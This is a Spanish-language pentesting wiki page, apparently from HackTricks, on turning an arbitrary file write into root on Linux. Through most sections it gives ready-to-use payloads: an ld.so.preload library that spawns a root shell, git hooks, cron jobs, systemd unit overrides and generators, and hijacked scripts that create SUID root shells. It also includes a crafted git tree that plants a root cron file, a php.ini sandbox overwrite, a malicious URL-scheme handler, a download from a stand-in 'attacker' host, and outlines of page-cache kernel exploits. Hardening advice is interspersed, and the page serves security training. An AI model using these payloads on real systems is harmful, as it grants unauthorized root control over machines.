# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>Escritura arbitraria de archivos como root

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload` es una lista de ámbito del sistema de objetos compartidos que el enlazador dinámico carga antes que otros objetos compartidos. El modo de ejecución segura impone restricciones adicionales a la precarga, por lo que una ruta de biblioteca como `/tmp/pe.so` no es una técnica universal para binarios SUID.\
Si puedes crear o modificar este archivo, un proceso que lo cargue cargará la biblioteca indicada antes que sus otros objetos compartidos, lo que permitirá ejecutar código en el contexto de ese proceso.<sup>[[12]](#references)</sup>

Por ejemplo: `echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>Salida de OCR como escritura de archivos restringida

Un servicio de OCR que permite a quien lo invoca elegir el nombre del archivo guardado puede convertir el texto reconocido de una imagen en una primitiva de **escritura de archivos restringida** . Los bytes guardados son el texto reconocido, no los bytes de la imagen, así que comprueba que la salida del OCR no tenga errores de sintaxis. Si el destino permitido admite ejecución web y permite un nombre de archivo `.php`, ese texto puede ejecutarse cuando se solicite. En MakeSense, una aplicación de OCR accesible localmente guardaba el texto en `/saved/`; luego, su servidor PHP ejecutado como root ejecutaba el archivo guardado como root. La escritura estaba limitada a ese directorio; no se demostró ninguna vulnerabilidad de recorrido de rutas.<sup>[[37]](#references)</sup>

El privilegio obtenido al ejecutar el archivo es el del **proceso que sirve PHP**, no automáticamente el del proceso que escribe mediante OCR. Confirma la configuración de ejecución del destino y la identidad del proceso en tiempo de ejecución: si el proceso de OCR se ejecuta como root y el servidor web como usuario sin privilegios, PHP no se ejecutará como root.<sup>[[37]](#references)</sup> Compara con el [patrón de carga directa al directorio raíz web](../../pentesting-web/file-upload/).

### <span class="translation-source-anchor" id="git-hooks"></span>Hooks de Git

Los **hooks de Git** son scripts ejecutables que se ejecutan ante eventos de un repositorio, incluidas las operaciones de confirmación y fusión. Si un **script o usuario con privilegios** realiza esas acciones y un atacante puede **escribir en la carpeta `.git`**, el hook puede usarse para **escalar privilegios**.<sup>[[13]](#references)</sup>

Por ejemplo, es posible **generar un script** en un repositorio git, dentro de **`.git/hooks`** , para que se ejecute siempre que se cree una nueva confirmación:

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>Recorrido de rutas en la exportación de árboles de Git con privilegios

Un sincronizador con privilegios puede evitar una extracción y, en su lugar, enumerar un repositorio influido por un atacante mediante `git ls-tree`, leer cada blob con `git cat-file`, unir la ruta informada con un directorio de preparación y escribir el archivo por sí mismo. Esto se convierte en una **escritura arbitraria de archivos con los privilegios del sincronizador** cuando combina `-c safe.directory=*` (que desactiva la protección de Git frente a repositorios propiedad de otro usuario) con la ausencia de una comprobación que limite el destino. Un nombre de entrada del árbol que sea una ruta absoluta hace que `os.path.join(stage, name)` de Python descarte `stage`; un nombre relativo que contenga `../` escapa del directorio cuando el sistema de archivos lo resuelve. Como la aplicación materializa el árbol sin procesar en vez de pedirle a Git que lo extraiga, el rechazo de rutas durante la extracción nunca protege el destino de escritura.<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

Busca este patrón de código en servicios que se ejecutan como root, temporizadores, agentes de despliegue, importadores de plantillas y tareas de copia de seguridad/restauración:<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

Una entrada del árbol se codifica como `<mode> SP <name> NUL <raw object ID>`. La opción `git hash-object --literally` permite deliberadamente datos de objeto que el análisis normal o `git fsck` podrían rechazar, por lo que un clon desechable puede construir un árbol cuyo nombre de archivo sea una ruta de destino absoluta. Este ejemplo crea un blob de archivo cron, envuelve el árbol manipulado en una confirmación y mueve una rama hasta ella; la explotación sigue requiriendo permiso para actualizar un repositorio que consume el trabajo privilegiado y un servidor Git que acepte el objeto malformado.<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

El endurecimiento debe abarcar tanto la incorporación al repositorio como la operación final en el sistema de archivos:<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- Sustituya `safe.directory=*` por los repositorios exactos en los que el servicio debe confiar y, cuando sea posible, procese los repositorios sin privilegios de root.
- Rechace los nombres absolutos y cualquier componente `.` o `..` antes de materializar los archivos. Después de unir las rutas, canonice el resultado y verifique que el destino permanezca dentro de la raíz prevista.
- Evite las condiciones de carrera entre la comprobación y la apertura de enlaces simbólicos: abra con respecto a un descriptor de directorio de confianza y, en Linux, use `openat2()` con `RESOLVE_BENEATH` y `RESOLVE_NO_SYMLINKS` para las rutas controladas por un atacante.
- Prefiera una extracción normal en un directorio aislado a reimplementar la extracción a partir de la salida de plumbing. Si es necesario incorporar objetos sin procesar, habilite la validación del lado de recepción, como `receive.fsckObjects=true`; no rebaje la severidad de los hallazgos `receive.fsck.*` relacionados con nombres de ruta que hacen falta para rechazar árboles manipulados.

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>Despliegue privilegiado de configuración

Algunos servicios de administración almacenan el estado del sistema previsto en un archivo de configuración y luego lo despliegan con privilegios elevados. Por ejemplo, [openmediavault almacena la configuración en `/etc/openmediavault/config.xml`](https://docs.openmediavault.org/en/7.x/faq.html), y su [interfaz RPC](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html) puede aplicar cambios en los servicios. Si una cuenta con menos privilegios puede escribir o reemplazar ese archivo, compruebe si también puede solicitar un despliegue autorizado y si el módulo seleccionado procesa como root el campo modificado. Las claves de cuenta SSH, los comandos programados y la instalación de paquetes tienen requisitos previos distintos; la mera presencia de un archivo o que un archivo XML permita escritura no demuestra que se cumpla ninguno de ellos. Compruebe los permisos del archivo y de los directorios superiores, los grupos del usuario y la autorización RPC, la versión instalada y el consumidor real, sin editar la configuración ni invocar una operación de aplicación durante el reconocimiento.

Las definiciones de acciones de Fail2Ban en `/etc/fail2ban/action.d/` constituyen otra frontera de configuración privilegiada. Un usuario que pueda escribir y buscar en ese directorio quizá pueda reemplazar una definición de acción o añadir una anulación, pero los permisos del directorio por sí solos no demuestran que pueda ejecutar código. Confirme que una cárcel habilitada seleccione realmente la acción afectada, que el servicio Fail2Ban la ejecute con privilegios superiores y que vayan a producirse una recarga o un reinicio autorizados y un evento de bloqueo coincidente. Un permiso sudo no relacionado para reiniciar Fail2Ban solo es pertinente si se aplica a la invocación exacta del servicio y se carga la definición modificada. [La configuración de acciones de Fail2Ban](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5) documenta la relación entre el directorio de acciones y las cárceles; su [acción de ejemplo](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf) muestra que `actionban` se ejecuta al producirse un bloqueo, con los privilegios del usuario del servicio. Inspeccione los permisos y la configuración efectiva sin cambiar acciones ni provocar bloqueos durante el reconocimiento.

Existe otra frontera cuando una cárcel habilitada de Fail2Ban utiliza una acción de correo enriquecida con WHOIS. [CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm) consistía en texto WHOIS no confiable enviado mediante una canalización a `mail` de GNU mailutils, cuyo procesamiento de caracteres de escape podía ejecutar un comando. Un usuario con menos privilegios que pueda escribir archivos podría influir en la respuesta si puede modificar la configuración de sobrescritura del servidor del **cliente WHOIS seleccionado** ; [El `whois.conf(5)` de Debian](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html) documenta uno de esos archivos, pero su ruta y uso varían según la instalación. Revisa la cárcel/acción efectiva, la identidad del servicio, el cliente WHOIS real y la ruta de configuración, la implementación de correo, el control de respuestas y la corrección del proveedor instalada o el backport. Un archivo de configuración de WHOIS escribible, una versión de Fail2Ban o una acción de correo por sí solos no prueban esta cadena; evita consultar un servidor externo o activar bloqueos durante la enumeración pasiva.

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>Creación de archivos TFTP y hooks de paquetes privilegiados

Un servicio TFTP accesible puede cruzar un límite entre contenedores o usuarios locales cuando la configuración **efectiva** de tftpd-hpa se ejecuta como root, expone la raíz del sistema de archivos como directorio `--secure` y habilita `--create`. [El manual de tftpd-hpa](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html) describe las opciones de creación y usuario. Esto podría permitir crear un archivo nuevo en un directorio de configuración privilegiado, como `/etc/apt/apt.conf.d/`; aun así, puede que no sea posible reemplazar un archivo existente. [El manual de configuración de APT](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html) documenta los comandos `APT::Update::Pre-Invoke`. Un `apt update` ejecutado como root puede convertirse en el proceso consumidor con mayores privilegios **solo si** lee el archivo de configuración nuevo. Confirma los argumentos e identidad reales del daemon en ejecución, la accesibilidad y el filtrado de red, la política de creación del directorio de destino, el alcance efectivo de la configuración de APT y una invocación privilegiada posterior. Un archivo predeterminado, un directorio de destino escribible o un comando de APT programado por sí solos no prueban toda la ruta. El análisis pasivo debe limitarse a leer configuraciones y metadatos locales acotados, sin subir archivos ni invocar APT.

### <span class="translation-source-anchor" id="cron--time-files"></span>Archivos de cron y de temporizadores

Si puedes **escribir archivos relacionados con cron que ejecuta root**, normalmente puedes lograr la ejecución de código la próxima vez que se ejecute el trabajo. Entre los objetivos interesantes se incluyen:<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- El crontab propio de root en `/var/spool/cron/` o `/var/spool/cron/crontabs/`
- Temporizadores de `systemd` y los servicios que activan

Comprobaciones rápidas:

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

Vías habituales de abuso:

- **Añade un nuevo trabajo de cron de root** a `/etc/crontab` o a un archivo de `/etc/cron.d/`
- **Reemplaza un script** que ya ejecute `run-parts`
- **Introduce una puerta trasera en el destino de un temporizador existente** modificando el script o binario que ejecuta

Ejemplo mínimo de carga útil para cron:

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

Si solo puedes escribir dentro de un directorio de cron utilizado por `run-parts`, deja allí un archivo ejecutable:

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- `run-parts` suele ignorar los nombres de archivo que contienen puntos, así que es preferible usar nombres como `backup` en lugar de `backup.sh`.<sup>[[15]](#references)</sup>
- Algunos sistemas usan temporizadores de `systemd` en vez del cron clásico, pero la idea del abuso es la misma: **modificar lo que root ejecutará más adelante**.<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>Archivos de servicio y socket

Si puedes escribir **archivos de unidad de `systemd`** o archivos a los que estos hacen referencia, podrías conseguir ejecutar código como root al recargar y reiniciar la unidad, o esperando a que se active la ruta de activación del servicio/socket.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Comprueba también los permisos de escritura y búsqueda en el propio directorio de unidades del sistema, incluidas las ACL: un usuario puede crear una unidad nueva en `/etc/systemd/system` aunque no tenga permiso para leer el directorio o listar su contenido. Esa ruta por sí sola no inicia nada. Confirma que el gestor del sistema cargará la unidad nueva, que quien la invoque tiene permisos efectivos para ejecutar como root `systemctl start` o `restart` para su nombre (o dispone de otra ruta de activación privilegiada), y que el servicio se ejecuta con la identidad prevista. Si se modifica en disco una unidad existente que ya está cargada, quizá sea necesario ejecutar `daemon-reload`; las unidades con nombres nuevos tienen un comportamiento de carga distinto. Revisa los argumentos y las exclusiones exactos de sudo antes de considerar suficiente una regla de reinicio con comodines. Consulta la [ruta de búsqueda de unidades de systemd](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html) y la [semántica de carga y recarga de systemctl](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html).

Entre los objetivos interesantes se incluyen:

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- Anulaciones de tipo drop-in en `/etc/systemd/system/<unit>.d/*.conf`
- Scripts o binarios de servicio a los que hacen referencia `ExecStart=`, `ExecStartPre=`, `ExecStartPost=`
- Rutas `EnvironmentFile=` modificables cargadas por un servicio root

Comprobaciones rápidas:

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

Vías de explotación habituales:

- **Sobrescribe `ExecStart=`** en una unidad de servicio propiedad de root que puedas modificar
- **Añade una anulación drop-in** con un `ExecStart=` malicioso y borra primero el anterior
- **Instala una puerta trasera en el script/binario** al que ya hace referencia la unidad
- **Secuestra un servicio activado por socket** modificando el archivo `.service` correspondiente que se inicia cuando el socket recibe una conexión

Ejemplo de anulación maliciosa:

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

Flujo de activación habitual:

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

Si no puedes reiniciar los servicios por tu cuenta, pero puedes editar una unidad activada por socket, quizá solo tengas que **esperar a que un cliente se conecte** para activar la ejecución como root del servicio con puerta trasera.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>Directorios de generadores de systemd

Los **generadores del sistema** son ejecutables que el gestor del sistema inicia antes de cargar los archivos de unidad, tanto durante el arranque como al recargar la configuración. Por lo tanto, el acceso de escritura a un directorio de generadores del sistema (o a un generador ejecutable existente) permite ejecutar código como root directamente; es fácil pasar esto por alto en una auditoría que solo comprueba archivos `*.service` y `*.timer`.<sup>[[35]](#references)[[36]](#references)</sup>

El orden de búsqueda habitual es `/run/systemd/system-generators/`, `/etc/systemd/system-generators/`, `/usr/local/lib/systemd/system-generators/` y `/usr/lib/systemd/system-generators/` (algunas distribuciones exponen `/lib/systemd/system-generators/` mediante la fusión de `/usr`). Un ejecutable con el mismo nombre en un directorio anterior oculta al de los directorios posteriores. No confundas estos **directorios de ejecutables de entrada** con `/run/systemd/generator`, `/run/systemd/generator.early` y `/run/systemd/generator.late`, que contienen la salida transitoria de unidades generada por los generadores.<sup>[[35]](#references)</sup>

Comprobaciones rápidas:

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

Un generador recién creado debe tener activado el permiso de ejecución. Si el mecanismo de escritura controla los bytes, pero no el modo, apunta a un generador que ya sea ejecutable; al truncarlo directamente, normalmente se conservan sus metadatos. Si se puede escribir en el directorio, crea una nueva entrada y márcala como ejecutable.<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

Para activar `systemctl daemon-reload` en el administrador del **sistema** se necesita la autorización adecuada, pero esto vuelve a ejecutar todos los generadores del sistema; de lo contrario, espera a que se produzca una recarga privilegiada, una operación de paquete o un reinicio. Los directorios de generadores de usuario, como `~/.config/systemd/user-generators/`, se ejecutan en el administrador de usuario y por sí solos **no** proporcionan acceso de root.<sup>[[35]](#references)</sup>

Para reforzar la seguridad y buscar actividad sospechosa, verifica cada componente de la ruta y las ACL, no solo los bits de modo finales; establece una línea base de los hashes y la propiedad de los paquetes de los generadores, y alerta ante cambios de creación, renombrado, contenido o permisos en todos los directorios de entrada de generadores del sistema. Es importante vigilar la escritura porque un generador de ejecución única puede eliminarse tras ejecutarse, mientras que el árbol de unidades generado en `/run/systemd/generator*` se vuelve a crear durante la siguiente recarga.<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>Sobrescribir un `php.ini` restrictivo utilizado por un entorno aislado de PHP con privilegios

Algunos demonios personalizados validan el PHP proporcionado por el usuario ejecutando `php` con un **`php.ini` restringido** (por ejemplo, `disable_functions=exec,system,...`). Si el código aislado aún tiene **algún mecanismo de escritura** (como `file_put_contents`) y puedes acceder a la **ruta exacta de `php.ini`** que utiliza el demonio, puedes **sobrescribir esa configuración** para eliminar las restricciones y luego enviar una segunda carga útil que se ejecute con privilegios elevados.<sup>[[2]](#references)</sup>

Flujo habitual:

1. La primera carga útil sobrescribe la configuración del entorno aislado.
2. La segunda carga útil ejecuta código una vez que se han vuelto a habilitar las funciones peligrosas.

Ejemplo mínimo (sustituye la ruta que utiliza el demonio):

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

Si el demonio se ejecuta como root (o valida usando rutas propiedad de root), la segunda ejecución obtiene un contexto de root. Esto es, esencialmente, una **escalada de privilegios mediante la sobrescritura de la configuración** cuando el entorno de ejecución aislado aún puede escribir archivos.

### binfmt_misc

`binfmt_misc` expone registros en `/proc/sys/fs/binfmt_misc`; cada registro asocia un patrón de tipo de archivo con un intérprete. El impacto en los privilegios depende de quién pueda cambiar el registro y de qué proceso ejecute después el archivo coincidente, así que verifica esos requisitos antes de considerarlo una vía de escalada de privilegios.<sup>[[21]](#references)</sup>

Un auxiliar ejecutable con `CAP_DAC_OVERRIDE` puede constituir una vía de registro independiente si acepta datos controlados por quien lo invoca y los escribe en `/proc/sys/fs/binfmt_misc/register`, incluso cuando quien lo invoca no puede escribir directamente en ese nodo. Revisa la entrada y el comportamiento de escritura del auxiliar sin ejecutarlo durante la enumeración. Si una regla registrada usa la marca `C`, el intérprete recibe credenciales basadas en el binario coincidente; por lo tanto, un archivo coincidente SUID propiedad de root puede ejecutar como root un intérprete controlado por quien lo invoca. Confirma el montaje de `binfmt_misc` y la política de registro, la capacidad efectiva del auxiliar, la regla exacta y la ruta del intérprete, el objetivo ejecutable SUID, y si `no_new_privs` o un montaje `nosuid` suprime la transición SUID. Un bit de capacidad o una cadena de ruta incrustada por sí solos son solo pistas para investigar.<sup>[[21]](#references)</sup> Consulta [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) para conocer las condiciones de supresión de SUID.

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>Sobrescribir los controladores de esquema (como http: o https:)

Los entornos de escritorio usan asociaciones MIME y archivos de escritorio para elegir una aplicación para los esquemas URI; un atacante que pueda escribir en los directorios de configuración por usuario y de archivos de escritorio pertinentes puede redirigir esos esquemas a un lanzador bajo su control. Al modificar el archivo `$HOME/.config/mimeapps.list` para que los controladores de URL HTTP y HTTPS apunten a un archivo malicioso (por ejemplo, `x-scheme-handler/http=evil.desktop` y `x-scheme-handler/https=evil.desktop`), un clic del usuario puede invocar ese archivo de escritorio.<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>Ejecución por root de scripts/binarios modificables por el usuario

Si un flujo de trabajo privilegiado ejecuta algo como `/bin/sh /home/username/.../script` (o cualquier binario dentro de un directorio propiedad de un usuario sin privilegios), puedes secuestrarlo:<sup>[[1]](#references)</sup>

- **Detecta la ejecución:** supervisa los procesos con pspy para detectar cuándo root invoca rutas controladas por el usuario.<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **Confirma que se puede escribir:** asegúrate de que tanto el archivo de destino como su directorio sean propiedad de tu usuario o que este tenga permiso de escritura.
- **Secuestra el objetivo:** haz una copia de seguridad del binario/script original y coloca una carga útil que cree un shell SUID (o realice cualquier otra acción como root); luego, restaura los permisos:

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **Activa la acción privilegiada** (por ejemplo, pulsa un botón de la interfaz que inicie el programa auxiliar). Cuando root vuelva a ejecutar la ruta secuestrada, obtén el shell con privilegios elevados mediante `./rootshell -p`.

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>Modificación de archivos binarios privilegiados solo en la caché de páginas

Algunos errores del kernel no modifican el archivo **en disco**. En cambio, permiten modificar únicamente la **copia de la caché de páginas** de un archivo legible. Si puedes apuntar a un binario **setuid** o que, de otro modo, **ejecute root** , la siguiente ejecución podría usar desde la memoria bytes controlados por el atacante y elevar privilegios, aunque el hash del archivo en disco no haya cambiado.<sup>[[3]](#references)[[4]](#references)</sup>

Conviene entender esto como una **primitiva de escritura de archivos solo en tiempo de ejecución**:<sup>[[3]](#references)</sup>

- **El disco permanece intacto**: el inodo y los bytes en disco no cambian
- **La memoria queda modificada**: los procesos que leen o ejecutan la página almacenada en caché obtienen el contenido modificado por el atacante
- **El efecto es temporal**: el cambio desaparece tras reiniciar o desalojar la caché

Esta primitiva se sitúa entre la **escritura arbitraria de archivos** clásica y errores antiguos de **abuso de la caché de páginas** , como Dirty COW / Dirty Pipe:<sup>[[3]](#references)</sup>

- Dirty COW dependía de una condición de carrera
- Dirty Pipe tenía restricciones en la posición de escritura
- Una primitiva que solo afecta a la caché de páginas puede ser más fiable si la ruta vulnerable permite escribir directamente en páginas almacenadas en caché y respaldadas por archivos

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>Flujo genérico de escalada de privilegios

1. Obtén una primitiva del kernel que pueda escribir en **páginas de la caché de páginas respaldadas por archivos**
2. Úsalo contra un **binario privilegiado legible** u otro archivo ejecutado por root
3. Activa la ejecución **antes** de que la página se expulse de la caché
4. Consigue ejecutar código como root mientras el archivo en disco sigue pareciendo intacto

Objetivos de gran valor habituales:

- Binarios **setuid-root**
- Ayudantes iniciados por **servicios de root**
- Binarios que suelen ejecutarse desde **contenedores que comparten el kernel del host y la caché de páginas**

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>Ejemplo de ruta con AF_ALG + `splice()`

Copy Fail (CVE-2026-31431) es un buen ejemplo de esta clase. La ruta vulnerable estaba en la API de espacio de usuario de criptografía de Linux (`AF_ALG` / `algif_aead`):<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()` puede transferir referencias a páginas de la caché de páginas desde un archivo legible a la lista dispersa de TX criptográfica
- La ruta de descifrado `algif_aead` in situ reutilizaba los búferes de origen y destino
- A continuación, `authencesn` escribía en la región de la etiqueta de destino
- cuando esa región aún hacía referencia a páginas de archivo insertadas con splice, la escritura terminaba en la **caché de páginas del archivo objetivo**

Así que la técnica interesante no es la CVE en sí, sino el patrón:

- **introducir páginas de caché respaldadas por archivos en un subsistema del kernel**
- hacer que el subsistema **las trate como salida modificable**
- provocar una pequeña sobrescritura controlada en memoria

La PoC pública usó repetidas **escrituras de 4 bytes** para modificar `/usr/bin/su` en memoria y luego ejecutarlo.<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>Ejemplo de ruta con ESP / XFRM + clon TEE de netfilter

DirtyClone (CVE-2026-43503) muestra otra variante del mismo patrón de **escritura a root solo en la caché de páginas** , pero esta vez el punto de escritura es el **descifrado IPsec ESP** en lugar de `AF_ALG`.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

La técnica importante es el **paso de blanqueo de metadatos**:

- `splice()` coloca una **página de la caché de páginas, respaldada por un archivo de solo lectura** en un paquete ESP sobre UDP
- la mitigación original de DirtyFrag etiquetaba ese skb con `SKBFL_SHARED_FRAG` para que `esp_input()` **copiara antes de descifrar**
- netfilter `TEE` duplica el paquete mediante `nf_dup_ipv4()` -> `__pskb_copy_fclone()`
- el clon conserva la **misma referencia de página física de la caché de páginas** , pero pierde `SKBFL_SHARED_FRAG`
- `esp_input()` entonces considera que el clon es seguro y ejecuta el descifrado **in situ de `cbc(aes)`** sobre la página respaldada por el archivo

Así que la lección para quien revisa el código va más allá de la CVE: si una mitigación depende de los **metadatos de skb/página** para decidir si una operación debe copiar primero, cualquier **ruta de clonación/copia que conserve la página subyacente pero descarte los metadatos** puede reabrir silenciosamente la primitiva de escritura.

Flujo de explotación típico:

1. `unshare(CLONE_NEWUSER | CLONE_NEWNET)` para obtener **`CAP_NET_ADMIN` dentro de un espacio de nombres de red privado**
2. activar la interfaz loopback e instalar una regla de **`TEE` de netfilter** en `mangle/OUTPUT`
3. instalar **asociaciones de seguridad (SA) de transporte XFRM ESP** mediante `NETLINK_XFRM`
4. codificar cada palabra objetivo de 4 bytes en el campo `seq_hi` de la SA (el truco de selección de palabras de DirtyFrag)
5. enviar el paquete ESP-in-UDP ensamblado para que el **clon TEE** llegue a `esp_input()` y descifre **in situ**
6. repetir hasta que la copia en la caché de páginas de `/usr/bin/su` u otro ejecutable privilegiado contenga código controlado por el atacante

En la práctica, el impacto es el mismo que en el ejemplo de `AF_ALG`: el archivo del disco permanece intacto, pero `execve()` utiliza los **bytes modificados de la caché de páginas** y otorga acceso root.<sup>[[8]](#references)[[9]](#references)</sup>

Comprobaciones útiles de exposición para esta variante:

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

La reducción de la superficie de ataque a corto plazo también depende de la ruta en este caso: actualizar a un kernel que incluya `48f6a5356a33` corrige la ruta de clonación, mientras que bloquear la carga automática de `xt_TEE` elimina el **paso de blanqueo de indicadores** y bloquear `esp4` / `esp6` elimina el **punto de descifrado**.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>Exposición y búsqueda de indicios

Si sospechas de esta clase de error, no te fíes únicamente de las comprobaciones de integridad del disco. Comprueba también:

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

Los valores de configuración siguientes distinguen una interfaz que se puede cargar de una integrada en el kernel; las reglas de compilación de criptografía asignan `CONFIG_CRYPTO_USER_API_AEAD` a `algif_aead`.<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`: `algif_aead` se puede cargar y descargar como módulo
- `CONFIG_CRYPTO_USER_API_AEAD=y`: la interfaz está integrada en el kernel
- los binarios setuid son buenos objetivos porque basta con modificar únicamente la caché de páginas para convertir un acceso local inicial en acceso root

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>Reducción de la superficie de ataque para la ruta de `algif_aead`

Si la interfaz vulnerable la proporciona un módulo cargable:<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

Si está compilada en el kernel, algunos informes indican que bloquear la ruta de inicialización con:<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

También conviene recordar este tipo de mitigación para otras vulnerabilidades LPE del kernel: si la explotación depende de una interfaz opcional específica, desactivarla o incluirla en una lista negra puede interrumpir la ruta de explotación incluso antes de que sea posible actualizar el kernel por completo.<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Referencias

